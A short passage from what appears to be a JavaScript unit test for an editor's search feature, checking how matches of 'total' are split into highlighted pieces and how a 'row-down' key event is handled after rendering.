  expect(p.view.find.pieces(2, { accent: "#aa0000" }).map((x: any) => x[0])).toEqual(["let sum = ", "total", " + ", "total", ";"]);
  p.view.render(p.cx);
  expect([p.view.find.hear("row-down:1", p.cx), hear("row-down:1", p.cx)]).toEqual([false, true]);
});
